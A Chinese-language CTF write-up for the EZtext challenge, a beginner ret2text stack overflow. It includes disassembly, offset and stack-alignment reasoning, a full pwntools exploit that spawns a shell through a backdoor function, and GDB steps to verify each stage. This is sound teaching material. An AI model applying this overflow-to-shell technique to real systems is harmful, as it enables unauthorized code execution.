---
aliases:
  - "/knowledge/class/1_2025moe/%E5%8A%A8%E6%80%81/03-eztext/"
---
# [2] EZtext —— 第一个 ret2text

> 这是整套里**第一道真正的栈溢出**。目标很朴素：算出偏移、覆盖返回地址、
> 跳进程里已有的后门函数。搞懂它，后面所有 ROP 题都是它的变体。

## 1. 附件与保护

```
pwn  (ELF 64-bit, 动态链接, not stripped)
```

| 保护 | 状态 |
|---|---|
| Arch | amd64 |
| PIE | **关闭**（EXEC） |
| Canary | **关闭** |
| NX | 开启 |
| RELRO | Partial |

**PIE 和 Canary 都没开**——这意味着地址固定、不用泄露、溢出了也没人管。经典入门配置。

## 2. 逆向分析

### 2.1 有三个关键函数

```bash
nm ./pwn | grep -E ' [Tt] ' | grep -viE '_|plt'
```

```
0000000000401293 T main
00000000004011df T overflow      ← 漏洞所在
00000000004011b6 T treasure      ← 后门
```

### 2.2 treasure：后门长什么样

```asm
00000000004011b6 <treasure>:
  4011b6:  endbr64
  4011ba:  push   rbp
  4011bb:  mov    rbp,rsp
  4011be:  lea    rax,[rip+0xe43]        # 402008
  4011c5:  mov    rdi,rax
  4011c8:  call   puts@plt                ; puts("Congratulations! You got the secret!")
  4011cd:  lea    rax,[rip+0xe59]        # 40202d
  4011d4:  mov    rdi,rax
  4011d7:  call   system@plt              ; system("/bin/sh")
  4011dc:  nop
  4011dd:  pop    rbp
  4011de:  ret
```

`0x40202d` 处就是 `"/bin/sh"`（在 `.rodata` 里，紧跟恭喜语后面）。

**所以只要把返回地址改成 `0x4011b6`，就能拿 shell。** 不用泄露、不用找 gadget——这就是「ret2text」：**返回到程序自己的 .text 段里现成的代码**。

### 2.3 overflow：漏洞点

```asm
00000000004011df <overflow>:
  4011df:  endbr64
  4011e3:  push   rbp
  4011e4:  mov    rbp,rsp
  4011e7:  sub    rsp,0x20               ; 栈帧 0x20
  4011eb:  mov    [rbp-0x14],edi         ; 保存参数 n
  4011ee:  cmp    DWORD PTR [rbp-0x14],0x7
  4011f2:  jg     401205                 ; n > 7 才进入危险分支
  4011f4:  lea    rax,"（提示：长度不够）"
  4011fe:  call   puts@plt
  401203:  jmp    40122c
  401205:  mov    eax,[rbp-0x14]
  401208:  movsxd rdx,eax                 ; rdx = n（我们给的长度）
  40120b:  lea    rax,[rbp-0x8]           ; ★ 缓冲区在 rbp-0x8，只有 8 字节
  40120f:  mov    rsi,rax
  401212:  mov    edi,0x0
  401217:  call   read@plt                ; ★ read(0, rbp-0x8, n)  —— n 完全由我们控制
  40121c:  lea    rax,"OK,I receive your byte.and then?"
  401223:  call   puts@plt
  40122c:  leave
  40122d:  ret
```

两处问题叠加：

1. **缓冲区只有 8 字节**（`rbp-0x8`），却允许读 `n` 字节。
2. **`n` 是用户自己给的**（`main` 里先 `scanf` 一个数传进来），只要 `> 7` 就能溢出任意长。

这是教科书级栈溢出：`read` 长度不受限。

### 2.4 算偏移

栈帧布局（从低地址到高地址）：

```
        高地址
        ┌─────────────────┐
        │  返回地址 (ret)  │  ← rbp+8   ★ 我们要覆盖这个
        ├─────────────────┤
        │  saved rbp      │  ← rbp+0   （8 字节，填满就行）
        ├─────────────────┤
        │  ...            │  ← rbp-0x4
        ├─────────────────┤
        │  缓冲区 buf      │  ← rbp-0x8  ← read 起点
        └─────────────────┘
        低地址
```

从 `rbp-0x8` 到 `rbp+0` 是 **8 字节**（填满 saved rbp），
再到 `rbp+8`（ret）又要 **8 字节**。

所以 **偏移 = 8 + 8 = 16 字节**。

```
payload = [ 8 字节填充 | 8 字节填充/假 rbp ] + [ 覆盖的返回地址 ]
              ↑ buf 到 rbp      ↑ saved rbp
```

### 2.5 为什么要多塞一个 ret

直接写：

```python
payload = b'A'*16 + p64(0x4011b6)
```

**在部分环境会崩在 `system()` 里的 `movaps`**。原因是栈对齐：

- `call` 一个函数时，CPU 压入 8 字节返回地址，所以**函数入口处 `rsp % 16 == 8`**。
- 我们用 `ret` 覆盖返回地址，跳到 `treasure` 时，`rsp` 是 `rbp+16`，可能正好 `% 16 == 0`。
- `system()` 内部有 `movaps` 指令，要求 **16 字节对齐**，不对齐就 SIGSEGV。

**解决办法：在返回地址前面插一个「只有 `ret` 的 gadget」，白吃 8 字节，把对齐补回来。**

```python
payload = b'A'*16 + p64(0x40101a) + p64(0x4011b6)
                    └─ 纯 ret ─┘   └─ treasure ─┘
```

`0x40101a` 在几乎每个 glibc 程序里都有，就是 `_init` 里那条孤零零的 `ret`：

```bash
ROPgadget --binary ./pwn | grep ': ret$'
```
```
0x000000000040101a : ret
```

> **判断要不要对齐的实用标准**：
> 如果 `treasure` 里直接是 `system("/bin/sh")`，而你覆盖 ret 时**落在了 `call` 的下一层**，
> 那大概率需要对齐。不确定就加上——加一个 `ret` 只会多花 8 字节，不会出错。

## 3. 利用

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""[2] EZtext —— ret2text 入门"""
from pwn import *
context(arch='amd64', os='linux', log_level='info')
D = '/home/kali/moe/2 EZtext'

def start():
    return remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process(D + '/pwn', cwd=D)

RET      = 0x40101a     # 纯 ret，用于 16 字节栈对齐
TREASURE = 0x4011b6     # 后门：system("/bin/sh")

io = start()

io.sendlineafter(b'', b'32')                      # ① 先给 read 的长度，必须 > 7
io.sendafter(b'', flat(b'A'*16, RET, TREASURE))   # ② 16 填充 + ret 对齐 + 后门

io.sendline(b'echo PWNED; cat flag 2>/dev/null')
print(io.recvall(timeout=3).decode(errors='replace'))
```

关键点：

- 第一个 `sendlineafter(b'', b'32')`：`main` 先 `scanf("%d")` 拿长度，这里给 32（够长，>7）。
- `sendafter` 而不是 `sendlineafter`：**末尾不能多 `\n`**，否则返回地址后面跟个 `0x0a`，会把栈写歪。
- `flat` 会自动把整数打成 `p64`，也可以手写 `b'A'*16 + p64(RET) + p64(TREASURE)`。

### 实测结果

```
You need to understand the structure of the stack first.
Then how many bytes do you need to overflow the stack?
OK,I receive your byte.and then?
Congratulations! You got the secret!
PWNED
moectf{local_test_flag_2025}
```

## 4. GDB 调试命令

这题的调试重点是：**亲眼确认 16 这个偏移是对的**，以及**确认 ret 落到 treasure**。

### 4.1 先找 read 的位置下断

```bash
gdb -q ./pwn
```

```gdb
b *overflow+0x38        # 0x401217，read 调用处
r
```

程序会问长度，输入 `32`，然后停在 read 前。此时看参数：

```gdb
info registers edi rsi rdx
```

输出应类似：

```
edi  0x0                # fd = 0 (stdin)
rsi  0x7fffffffe4a8     # 缓冲区地址 = rbp-0x8
rdx  0x20               # 长度 = 32
```

### 4.2 ★ 最关键：算出 buf 到 ret 的距离

```gdb
p/x $rbp                # 比如 0x7fffffffe4b0
p/x $rsi                # 0x7fffffffe4a8  → 正好是 rbp-8，印证缓冲区位置
```

ret 的地址在 `rbp+8`：

```gdb
p/x $rbp+8              # 0x7fffffffe4b8
```

所以偏移 = `($rbp+8) - $rsi` = `0x7fffffffe4b8 - 0x7fffffffe4a8` = **0x10 = 16**。

**这一步就是「自己算偏移」的标准动作**，别背数字，现场量。

### 4.3 看完栈，再让 read 执行

```gdb
finish                  # 或 ni 走完 read
x/6gx $rsi              # 看我们写进去的内容覆盖了哪里
```

你应该看到：

```
0x...4a8:  0x4141414141414141   ← b'A'*8（buf 本身）
0x...4b0:  0x4141414141414141   ← b'A'*8（saved rbp 被覆盖）
0x...4b8:  0x000000000040101a   ← ★ ret 被改成对齐 gadget
0x...4c0:  0x00000000004011b6   ← ★ 后面是 treasure
```

### 4.4 断在 ret，确认真正跳过去

```gdb
b *overflow+0x4e        # 0x40122d，ret 指令
c
info registers rsp rip
x/2gx $rsp              # 栈顶两个值：先是 0x40101a，再是 0x4011b6
```

单步两条就能看到落地：

```gdb
si                      # 执行 ret → 跳到 0x40101a（那个白 ret）
si                      # 再 ret → 跳到 0x4011b6（treasure）
```

或者偷懒：`tbreak *0x4011b6` 然后 `c`，直接确认「有没有到 treasure」。

### 4.5 验证栈对齐（为什么需要那个 ret）

停在 `treasure` 入口时：

```gdb
p/x $rsp & 0xf
```

- 结果 `0x8` → 对齐正确（`call` 之后的正常状态），`system` 不会炸。
- 结果 `0x0` → 16 字节对齐，`movaps` 会崩 → 说明你**漏了那个 `ret` gadget**。

去掉 `p64(RET)` 再跑一次，你会亲眼看到崩在 `system` 里——这是理解「栈对齐」最快的方式。

### 4.6 看 system 的入参

```gdb
b system
c
x/s $rdi                # 应该是 "/bin/sh"
```

### 4.7 pwntools 挂 gdb

```python
io = start()
io.sendlineafter(b'', b'32')
gdb.attach(io, gdbscript='''
b *overflow+0x38
c
''')
pause()
io.sendafter(b'', flat(b'A'*16, 0x40101a, 0x4011b6))
```

### 4.8 命令速查

| 命令 | 作用 |
|---|---|
| `b *overflow+0x38` | 断在 read 前（0x401217） |
| `p/x $rbp` / `p/x $rsi` | 量 buf 与 rbp 的距离，自己算偏移 |
| `x/6gx $rsi` | 看溢出后栈被写成什么样 |
| `b *overflow+0x4e` | 断在 ret，确认栈顶是 `0x40101a, 0x4011b6` |
| `si` | 单步，看 ret 跳到哪 |
| `p/x $rsp & 0xf` | ★ 验证 16 字节栈对齐 |
| `b system` + `x/s $rdi` | 确认 `/bin/sh` 传进 system |
| `ROPgadget --binary ./pwn \| grep ': ret$'` | 找对齐用 ret |
